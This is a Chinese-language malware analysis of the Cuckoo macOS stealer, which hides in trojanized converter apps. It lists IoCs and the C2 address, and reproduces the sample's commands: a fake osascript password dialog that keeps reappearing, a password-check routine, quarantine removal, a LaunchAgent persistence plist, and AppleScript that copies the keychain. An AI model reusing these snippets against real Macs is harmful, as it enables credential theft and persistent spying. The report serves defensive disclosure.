# [事件] Cuckoo macOS窃密间谍木马伪装免费音乐转换器无限重弹假密码框

* **攻击类型**：密码框诱导（macOS 假系统设置密码框无限循环重弹） / 伪装应用投毒（Trojanized PUP，兼备 Infostealer 与 Spyware 能力）
* **活跃时间与地区**：2024 年 4 月 24 日首次发现样本上传至 VirusTotal（Iru / Kandji 于 2024 年 4 月 30 日披露，SentinelOne 于 2024 年 5 月 9 日披露变体激增） · 全球范围（二进制内置地区检查，显式排除亚美尼亚 `hy_AM`、白俄罗斯 `be_BY`、哈萨克斯坦 `kk_KZ`、俄罗斯 `ru_RU`、乌克兰 `uk_UA` 五国语言环境） · 截至 2024 年 5 月 9 日已从最初 4 款扩展至 18 款木马化 macOS 应用、至少 53 个 Mach-O 样本与 18 套 XOR 密钥，当时 macOS XProtect v2194 及 VirusTotal 主流引擎均未有效拦截
* **涉事软件与样本**：
  * **恶意家族**：`Cuckoo`（`Cuckoo Stealer`，C++ 编写、基于 Xcode 12.2 build `12B45b` 于 macOS 11 Big Sur build `20A2408` 编译的通用/单架构 Mach-O 二进制，兼容 x86_64 与 arm64）
  * **签名与 Bundle ID**：恶意主载荷 `Contents/MacOS/upd` 统一使用 Bundle ID `upd.upd`，为 `adhoc` 临时签名、`TeamIdentifier=not set`、未绑定 `Info.plist` 且未经 Apple 公证；应用包 `Contents/Resources/` 内嵌的正版应用包分别持有有效 Developer ID：`Yian Technology Shenzhen Co., Ltd (VRBJ4VRP)` 与 `FoneDog Technology Limited (CUAU2GTG98)`
  * **伪装应用（18 款）**：`DumpMedia Spotify Music Converter.app`、`DumpMedia Amazon Music Converter.app`、`DumpMedia DeezPlus.app`、`DumpMedia Pandora Music Converter.app`、`DumpMedia Video Converter.app`、`DumpMedia YouTube Music Converter.app`、`FoneDog Toolkit for Android on Mac.app`、`FoneDog Toolkit for iOS on Mac.app`、`FoneDog Data Recovery.app`、`FoneDog iPhone Cleaner.app`、`FoneDog PDF Compressor.app`、`FoneDog Video Converter.app`、`TuneSolo Apple Music Converter.app`、`TunesFun Apple Music Converter.app`、`iMyMac PDF Compressor.app`、`iMyMac Video Converter.app`、`App Uninstaller.app`、`PowerUninstall.app`
  * **分发站点与 C2**：分发站 `dumpmedia[.]com`、`tunesolo[.]com`、`fonedog[.]com`、`tunesfun[.]com`、`tunefab[.]com`；C2 地址 `http://146.70.80.123/static.php`、`http://146.70.80.123/index.php`
  * **高危权限与驻留位置**：AppleEvents、Finder、麦克风（Microphone）、下载目录（Downloads）TCC 权限；持久化驻留 `~/Library/LaunchAgents/com.dumpmedia.spotifymusicconverter.plist`（及其他对应应用名的 plist，Label `com.user.loginscript`）；隐藏目录 `~/.local-<UUID>/DumpMediaSpotifyMusicConverter` 与明文口令文件 `~/.local-<UUID>/pw.dat`
  * **样本哈希**：
    * DMG 安装包 `Spotify-music-converter.dmg`（SHA-256）：`254663d6f4968b220795e0742284f9a846f995ba66590d97562e8f19049ffd4b`
    * `DumpMediaSpotifyMusicConverter`（SHA-256）：`1827db474aa94870aafdd63bdc25d61799c2f405ef94e88432e8e212dfa51ac7`
    * `TuneSoloAppleMusicConverter`（SHA-256）：`d8c3c7eedd41b35a9a30a99727b9e0b47e652b8f601b58e2c20e2a7d30ce14a8`
    * `TuneFunAppleMusicConverter`（SHA-256）：`39f1224d7d71100f86651012c87c181a545b0a1606edc49131730f8c5b56bdb7`
    * `FoneDogToolkitForAndroid`（SHA-256）：`a709dacc4d741926a7f04cad40a22adfc12dd7406f016dd668dd98725686a2dc`
    * SentinelOne 另收录 53 个变体 Mach-O SHA-1（详见其 IoC 清单，含 `04a572b2a17412bba6c875a43289aac521f7b98d`、`0e3e58a2b19072823df2ec52f09e51acf0d0d724`、`fad49cac81011214d7fe3db7fc0bd663ef7bb353` 等）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：伪装免费多媒体/清理工具分发与 Gatekeeper 绕过引导

* **行为序列与强迫交互**：
  1. 受害者通过搜索引擎检索流媒体音乐转 MP3 或 iOS/Android 数据恢复工具（如 `DumpMediaSpotifyMusicConverter`），访问 `dumpmedia[.]com`、`tunesolo[.]com`、`fonedog[.]com`、`tunesfun[.]com` 或 `tunefab[.]com` 等站点并下载 `.dmg` 镜像文件（如 `Spotify-music-converter.dmg`）。
  2. 挂载 `.dmg` 后，常规 macOS 应用会提示用户将 `.app` 拖入 `/Applications` 文件夹，但该木马镜像内的安装界面刻意要求用户**右键点击（Right-Click）应用程序包并选择“打开（Open）”**。
  3. 由于恶意主二进制 `Contents/MacOS/upd` 仅为 `adhoc` 临时签名且无开发者公证，直接双击会被 macOS Gatekeeper 拦截；引导用户执行“右键 → 打开”可人为放行未经公证的恶意二进制。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（DMG 安装界面诱导绕过 Gatekeeper）】**
> * 挂载后的 DMG 镜像界面未按常规引导拖入 `/Applications`，而是直接指示用户右键点击应用程序图标并点击「Open」（「打开」）以跳过系统拦截。

#### 阶段 2：环境指纹校验、去隔离属性、持久化驻留与“真应用替身”启动

* **行为序列与强迫交互**：
  1. 放行执行后，`upd` 先通过 `popen()` 调用 `system_profiler SPHardwareDataType | awk '/Hardware UUID/{print $(NF)}'` 提取宿主机硬件 UUID，并与 C2 `146.70.80.123` 通信校验该 UUID 是否已感染过（若 C2 判定非首次运行，则仅执行到清除隔离属性即止）。
  2. 木马将自身复制到用户主目录隐藏文件夹 `~/.local-<UUID>/DumpMediaSpotifyMusicConverter`，并调用 `xattr -d com.apple.quarantine` 移除 AppTranslocation 临时路径下 `upd` 及隐藏副本的隔离标记。
  3. 调用 `getenv("LANG")` 截取前 5 字符与 `hy_AM;be_BY;kk_KZ;ru_RU;uk_UA;` 比对并结合 `_sem_open` 做单实例互斥；若命中上述五国语言环境则直接跳过恶意载荷，仅打开正版应用。
  4. 非排除地区环境下，木马在 `~/Library/LaunchAgents/` 写入 plist（如 `com.dumpmedia.spotifymusicconverter.plist`），标签为 `com.user.loginscript`，配置 `StartInterval` 为 60 秒并指向 `~/.local-<UUID>/DumpMediaSpotifyMusicConverter`，随后通过 `launchctl load -w` 加载持久化任务。
  5. 为掩盖异样，木马从自身 `Contents/Resources/` 目录提取内置的正版 `DumpMedia Spotify Music Converter.app`，执行 `cp -r` 复制到 `/Applications/` 并调用 `open -a` 启动正版软件界面给用户使用。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（全程后台静默部署，前台以内置正版转换器界面作为掩护）。

#### 阶段 3：无限循环重弹假“系统偏好设置”密码框与 TCC 权限诱导

* **行为序列与强迫交互**：
  1. 木马调用 `osascript` 弹出带有警告图标与掩码输入框的假系统对话弹窗，以“macOS 需要访问系统设置”为名索要系统管理员密码。
  2. 每当用户提交输入后，木马不直接退出，而是通过 macOS `Core Services Identity` 接口（`_CSIdentityQueryCreateForName` 与 `_CSIdentityAuthenticateUsingPassword`）针对当前 UID 用户名（`getpwuid(getuid())`）实时校验口令真伪。
  3. **强迫交互循环**：只要用户输入空密码、错误密码，**甚至点击弹窗上的「Cancel（取消）」按钮**，木马都会立即重新弹出完全相同的对话框，形成无限死循环，直到受害者输入正确的系统管理员密码为止；验证通过后立即将明文密码写入 `~/.local-<UUID>/pw.dat`。
  4. 获取口令后，木马继续执行多个 `osascript` / Finder 操作，在系统端触发针对 **Finder、麦克风（Microphone）与下载目录（Downloads）** 的 macOS 原生 TCC 授权提示要求用户点击允许；在采集完第三方应用数据后，木马还调用 `tccutil reset AppleEvents` 重置 AppleEvents 授权记录，随后再次拉起 `osascript` 操作 Finder。
* **真实诱骗原话 / 界面文案**：

> **【伪造系统设置密码弹窗（osascript 无限循环重弹）】**
> * 弹窗标题：`"System Preferences"`（「系统偏好设置」）
> * 弹窗正文：`"macOS needs to access System Settings"`（「macOS 需要访问系统设置」，配合 `with icon caution` 警示图标与 `with hidden answer` 隐藏输入掩码框，全程不明言索要密码，且点击「Cancel」或输错口令均会立即重弹）
>
> **【原文转述话术（原生 TCC 权限放行要求）】**
> * 原文指出，木马为继续执行后续文件与媒体操作，在端侧弹出系统 TCC 授权框要求用户同意其访问 Finder、麦克风与 Downloads 文件夹。

#### 阶段 4：系统静音、敏感文件/钥匙串/钱包全量窃密与 C2 外传

* **行为序列与强迫交互**：
  1. 执行 `osascript -e 'set volume output muted true'` 将系统音量静音（Iru 分析指出此举旨在配合 `screencapture` 截屏逻辑掩盖快门提示音，任务结束后再取消静音）。
  2. 收集系统基础信息（`sw_vers`、`system_profiler`、`ps aux`、`/Applications` 已安装应用列表）并连同明文口令拼接为回传字段（`macOS Password: %s\nBLD: %s\nPC Name: %s\nUser: %s\n`）。
  3. 批量扫荡第三方应用与浏览器敏感数据：
     * **浏览器**：Google Chrome、Microsoft Edge、Opera GX、Mozilla Firefox、Mozilla Thunderbird（`Login Data`、`Web Data`、Cookies、`logins.json`、`cookies.sqlite`、`formhistory.sqlite`、`places.sqlite`、`Local Storage`、`IndexedDB`、`Local/Sync Extension Settings`）。
     * **加密货币钱包（至少 16 类及扩展 ID）**：Ethereum、Electrum-LTC、ElectronCash、Monero、Jaxx、Guarda、Atomic、BitPay、MyMonero、Coinomi、Daedalus、Wasabi、Blockstream、Exodus、Ledger Live、Trezor 及多款 Chromium 钱包扩展。
     * **其他凭据与会话**：FileZilla（`recentservers.xml`、`sitemanager.xml`）、Steam（`loginusers.vdf`、`config.vdf`）、Discord（`Local Storage`）、Telegram Desktop（`tdata`）、`~/.zsh_history` 与 `~/.ssh`。
  4. 调用 `osascript` 控制 Finder 将 Safari 书签/Cookie/历史、用户钥匙串（`~/Library/Keychains`）与 Apple Notes 数据库（`NoteStore.sqlite`）复制至 `$TMPDIR` 临时目录，并检索桌面（Desktop）与文稿（Documents）中 20 类敏感扩展名文件（`txt`、`rtf`、`doc`、`docx`、`xls`、`xlsx`、`key`、`wallet`/`asc`、`ppk`、`rdp`、`sql`、`ovpn`、`kdbx`、`conf`、`json`、`jpg`、`dat`、`pdf`、`pem`）。
  5. 最终通过 `libcurl`（`curl_easy_setopt`）及 socket 将打包后的凭据与主机文件 POST 上传至 `http://146.70.80.123/static.php` 与 `index.php`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **1. 伪造假密码框的 `osascript` 命令与无限循环本地真伪校验**：
  木马在命令行使用 `osascript` 伪造“System Preferences”密码提示框（SentinelOne 与 Iru 均完整披露）：
  ```bash
  osascript -e 'display dialog "macOS needs to access System Settings" default answer "" with title "System Preferences" with icon caution with hidden answer'
  ```
  获取输入后，调用 Core Services Identity 框架函数 `TestPassword`（`passwordChecker()`）向本地认证中心验证当前用户密码，只要返回非 `1`（含用户点击 `Cancel` 导致的空值/异常）即循环重新弹窗，直到返回 `1` 后写入 `~/.local-<UUID>/pw.dat`：
  ```c
  BOOL TestPassword(int64_t passwdUser, int64_t password) {
      usernameStr = _CFStringCreateWithCString(0, passwdUser, 0x8000100);
      query = _CSIdentityQueryCreateForName(*_kCFAllocatorDefault, usernameStr, 1, 1, _CSGetDefaultIdentityAuthority());
      _CSIdentityQueryExecute();
      queryResult = _CSIdentityQueryCopyResults(query);
      if (_CFArrayGetCount() == 1) {
          firstValue = _CFArrayGetValueAtIndex(queryResult, 0);
          passwordString = _CFStringCreateWithCString(0, password, 0x8000100);
          successful = (_CSIdentityAuthenticateUsingPassword(firstValue, passwordString) != 0) ? 1 : 0;
          _CFRelease(passwordString);
      }
      return successful;
  }
  ```

* **2. 静态 XOR 字符串混淆与 `xattr` 隔离清除**：
  样本内含 223 处对 XOR 解密例程的交叉引用（SentinelOne 共收录 18 个不同变体的长 XOR 密钥，如 `6neCM1yILp7V3BbMpgfgYYE6KY`），动态解码后交由 `popen()` 执行系统命令，例如：
  ```bash
  sh -c system_profiler SPHardwareDataType | awk '/Hardware UUID/{print $(NF)}'
  sh -c xattr -d com.apple.quarantine "/Users/test/.local-E40EC858-5B4A-5B3F-B81F-161DF17D04F3/DumpMediaSpotifyMusicConverter"
  ```

* **3. LaunchAgent 每 60 秒轮询持久化与 AppleEvents TCC 重置**：
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
  <plist version="1.0">
  <dict>
     <key>Label</key>
     <string>com.user.loginscript</string>
     <key>ProgramArguments</key>
     <array>
        <string>/Users/test/.local-E40EC858-5B4A-5B3F-B81F-161DF17D04F3/DumpMediaSpotifyMusicConverter</string>
     </array>
     <key>StartInterval</key>
     <integer>60</integer>
  </dict>
  </plist>
  ```
  采集钥匙串、备忘录及桌面文档的 AppleScript 与静音/TCC 重置指令：
  ```bash
  osascript -e 'set volume output muted true'
  tccutil reset AppleEvents
  sh -c osascript<<EOD
  tell application "Finder"
  duplicate folder (POSIX file "/Users/test/Library/Keychains" as alias) to folder (POSIX file "/var/folders/.../T/Tak6rUS6eNwexzg" as alias) with replacing
  end tell
  EOD
  ```

* **4. 代码签名特征（`codesign -dvvv`）**：
  ```text
  Identifier=upd.upd
  Format=app bundle with Mach-O universal (x86_64 arm64)
  CodeDirectory v=20400 size=1536 flags=0x2(adhoc) hashes=38+7 location=embedded
  Signature=adhoc
  TeamIdentifier=not set
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Iru (Kandji): Cuckoo Behaves Like Cross Between Infostealer and Spyware](https://www.iru.com/blog/malware-cuckoo-infostealer-spyware)
  * [SentinelOne: macOS Cuckoo Stealer Detection and Defense](https://www.sentinelone.com/blog/macos-cuckoo-stealer-ensuring-detection-and-defense-as-new-samples-rapidly-emerge)
* [Malware: Cuckoo Behaves Like Cross Between Infostealer and Spyware - Kandji](https://www.kandji.io/blog/malware-cuckoo-infostealer-spyware)
